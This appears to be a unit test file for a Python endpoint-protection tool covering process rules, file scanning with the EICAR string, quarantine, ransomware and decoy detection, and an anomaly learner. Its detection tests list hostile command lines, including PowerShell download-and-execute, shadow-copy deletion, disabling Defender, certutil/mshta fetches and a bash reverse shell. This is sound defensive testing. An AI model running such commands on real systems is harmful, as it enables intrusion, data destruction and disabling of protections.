import os
import random
import tempfile
import unittest
from pathlib import Path
from unittest import mock

import ai
import pcguard as pg

# Assembled at run time so antivirus software does not flag this test file.
EICAR = ("X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-" + "ANTIVIRUS-TEST-FILE!$H+H*").encode()


class Base(unittest.TestCase):
    def setUp(self):
        temp = tempfile.TemporaryDirectory()
        self.addCleanup(temp.cleanup)
        self.dir = Path(temp.name) / "docs"
        self.dir.mkdir()
        patch = mock.patch.object(pg, "DATA", Path(temp.name) / "data")
        patch.start()
        self.addCleanup(patch.stop)
        self.alerts = []
        self.scanner = pg.Scanner()
        self.scanner.engine = None

    def alert(self, severity, kind, message, **_):
        self.alerts.append((severity, kind, message))

    def severities(self):
        return [a[0] for a in self.alerts]


class ProcessRules(unittest.TestCase):
    def judge(self, name, command, exe="", parent=""):
        return [severity for severity, _ in pg.judge_process(name, exe, command, parent)]

    def test_bad(self):
        for command in [
            "powershell.exe -nop -w hidden -enc " + "QUJD" * 20,
            "powershell -c IEX (New-Object Net.WebClient).DownloadString('http://x/a')",
            "powershell iwr http://x/a | iex",
            "vssadmin.exe delete shadows /all /quiet",
            "powershell Set-MpPreference -DisableRealtimeMonitoring $true",
            "mshta.exe https://x/a.hta",
            "certutil.exe -urlcache -f http://x/a a.exe",
            "bash -c 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'",
        ]:
            self.assertIn("HIGH", self.judge("x", command), command)

    def test_normal(self):
        for command in [
            "powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\\tools\\build.ps1",
            "powershell -Command Get-ChildItem", "vssadmin list shadows",
            "python -m http.server", "rundll32.exe shell32.dll,Control_RunDLL", "certutil -hashfile a.iso SHA256",
        ]:
            self.assertEqual([], self.judge("x", command), command)

    def test_context(self):
        self.assertEqual(["HIGH"], self.judge("cmd.exe", "cmd", parent="WINWORD.EXE"))
        self.assertEqual(["HIGH"], self.judge("svchost.exe", "", exe=r"C:\Users\me\svchost.exe"))
        self.assertEqual([], self.judge("svchost.exe", "", exe=r"C:\Windows\System32\svchost.exe"))


class Files(Base):
    def test_scan(self):
        cases = {"virus.com": (EICAR, "CRITICAL"), "bill.pdf.exe": (b"MZ..", "HIGH"),
                 "photo.jpg": (b"MZ....", "HIGH"), "notes.txt": (b"hello", None), "setup-1.2.exe": (b"MZ..", None)}
        for name, (content, expected) in cases.items():
            (self.dir / name).write_bytes(content)
            result = self.scanner.scan(self.dir / name)
            self.assertEqual(expected, result and result[0], name)

    def test_engine_verdicts(self):
        path = self.dir / "a.exe"
        path.write_bytes(b"MZ")
        self.scanner.engine_path = "engine"
        cases = [("ClamAV", (1, "a.exe: Win.Test FOUND\n"), "Win.Test"), ("ClamAV", (0, "a.exe: OK"), ""),
                 ("ClamAV", (2, "no database"), None),
                 ("Microsoft Defender", (2, "found 1 threats.\nThreat                  : Virus:X\n"), "Virus:X"),
                 ("Microsoft Defender", (2, "CmdTool: Failed with hr = 0x800106ba"), None),
                 ("Microsoft Defender", None, None)]
        for engine, output, expected in cases:
            self.scanner.engine = engine
            with mock.patch.object(pg, "run", return_value=output):
                self.assertEqual(expected, self.scanner.ask_engine(path))

    def test_quarantine_and_restore(self):
        path = self.dir / "virus.com"
        path.write_bytes(EICAR)
        pg.report_file(path, self.scanner, self.alert, block=True)
        self.assertFalse(path.exists())
        (item,) = pg.load_json("quarantine.json", {})
        pg.restore(item)
        self.assertEqual(EICAR, path.read_bytes())

    def test_unconfirmed_file_is_never_moved(self):
        path = self.dir / "bill.pdf.exe"
        path.write_bytes(b"MZ")
        pg.report_file(path, self.scanner, self.alert, block=True)
        self.assertEqual(["HIGH"], self.severities())
        self.assertTrue(path.exists())

    def test_new_download_is_scanned_once_finished(self):
        watch = pg.NewFileWatch([self.dir], self.scanner, self.alert)
        (self.dir / "virus.com").write_bytes(EICAR)
        watch.poll()
        self.assertEqual([], self.alerts)
        watch.poll()
        self.assertEqual(["CRITICAL"], self.severities())


class Ransomware(Base):
    def setUp(self):
        super().setUp()
        for i in range(20):
            (self.dir / f"{i}.pdf").write_bytes(b"%PDF-1.7 text")
        self.watch = pg.RansomwareWatch([self.dir], self.alert)

    def test_normal_work_is_quiet(self):
        for i in range(20):
            (self.dir / f"{i}.pdf").write_bytes(b"%PDF-1.7 edited text")
        for i in range(10):
            (self.dir / f"{i}.pdf").rename(self.dir / f"holiday {i}.pdf")
        self.watch.poll()
        self.assertEqual([], self.alerts)

    def test_scrambled(self):
        for i in range(6):
            (self.dir / f"{i}.pdf").write_bytes(os.urandom(64))
        self.watch.poll()
        self.assertEqual(["CRITICAL"], self.severities())

    def test_renamed(self):
        for i in range(12):
            (self.dir / f"{i}.pdf").rename(self.dir / f"{i}.pdf.locked")
        self.watch.poll()
        self.assertEqual(["CRITICAL"], self.severities())

    def test_decoy(self):
        (self.dir / pg.CANARY_NAME).write_bytes(b"encrypted")
        self.watch.poll()
        self.assertEqual(["CRITICAL"], self.severities())
        pg.cmd_remove_decoys(None)
        self.assertFalse((self.dir / pg.CANARY_NAME).exists())


class SystemChanges(Base):
    def test_new_and_changed(self):
        base = {"cron job": {"a": "1", "b": "1"}}
        with mock.patch.object(pg, "snapshot", return_value={"cron job": {"a": "1", "b": "2", "c": "1"}}):
            pg.compare_system(base, self.alert)
        self.assertEqual(["Changed cron job: b", "New cron job: c -> 1"], [a[2] for a in self.alerts])


class AI(Base):
    def launches(self, rng, count):
        apps = [("chrome.exe", r"C:\Program Files\Chrome", "explorer.exe", "--type=renderer --id={}"),
                ("svchost.exe", r"C:\Windows\System32", "services.exe", "-k netsvcs -p -s svc{}"),
                ("winword.exe", r"C:\Program Files\Office", "explorer.exe", "/n report{}.docx"),
                ("python.exe", r"C:\Python", "cmd.exe", "script{}.py --verbose")]
        for _ in range(count):
            name, folder, parent, tail = rng.choice(apps)
            exe = folder + "\\" + name
            yield ai.LaunchLearner.sample(name, exe, f"{exe} {tail.format(rng.randrange(1000))}", parent, False)

    def test_program_launches(self):
        rng = random.Random(1)
        brain = ai.Brain(pg.load_json, pg.save_json, self.alert)
        for sample in self.launches(rng, 600):
            brain.launches.add(sample)
        for i in range(30):  # one-off programs seen while learning must not hide new ones
            brain.launches.add(ai.LaunchLearner.sample(f"tool{i}.exe", rf"C:\Tools\{chr(97 + i % 26)}{i}\tool{i}.exe", f"tool{i}.exe", "explorer.exe", False))
        self.assertFalse(brain.launches.ready())  # a full day has not passed
        brain.launches.started -= ai.MIN_LAUNCH_AGE
        brain.launches.train_if_due()
        false_alarms = sum(brain.launches.judge(s)[0] > 1 for s in self.launches(rng, 1000))
        self.assertLess(false_alarms, 20)
        # A new program from a temporary folder, which no fixed rule calls HIGH.
        odd = ("updater.exe", r"C:\Temp\x\updater.exe", "updater.exe " + "aGVsbG8x" * 20, "winword.exe", True, {})
        brain.launch(*odd)
        self.assertEqual(["ai"], [a[1] for a in self.alerts])
        plain = ("newapp.exe", r"C:\Apps\newapp.exe", "newapp.exe --verbose", "explorer.exe", False, {})
        brain.launch(*plain)
        self.assertIn("newapp.exe", self.alerts[-1][2])
        # Once accepted, the same launch is normal.
        pg.cmd_ai(mock.Mock(action="accept"))
        brain.take_accepted()
        self.alerts.clear()
        brain.launch(*odd)
        self.assertEqual([], self.alerts)
        # Accepting it does not excuse the same program doing something else.
        brain.launch(odd[0], odd[1], "updater.exe https://x/ " + "QUJDRA==" * 90, "cmd.exe", True, {})
        self.assertEqual(1, len(self.alerts))

    def test_activity_needs_to_last(self):
        rng = random.Random(1)
        normal = lambda: [max(0, rng.gauss(m, s)) for m, s in
                          [(15, 8), (50, 4), (3, 1), (3, 1), (2, 1), (4, 1), (.7, .5), (.3, .3), (2.5, .4)]]
        brain = ai.Brain(pg.load_json, pg.save_json, self.alert)
        for _ in range(ai.MIN_ACTIVITY):
            brain.activity.add(normal())
        brain.activity.train_if_due()
        upload = [20, 50, 8, 3, 11, 4, .7, .3, 2.5]  # about 60 MB/s leaving the computer
        with mock.patch.object(brain.activity, "measure", side_effect=[normal(), upload, normal()] + [upload] * 3):
            for _ in range(5):
                brain.poll(0)
            self.assertEqual([], [a for a in self.alerts if a[1] == "ai" and a[0] != "INFO"])
            brain.poll(0)
        self.assertIn("uploaded", self.alerts[-1][2])


if __name__ == "__main__":
    unittest.main()
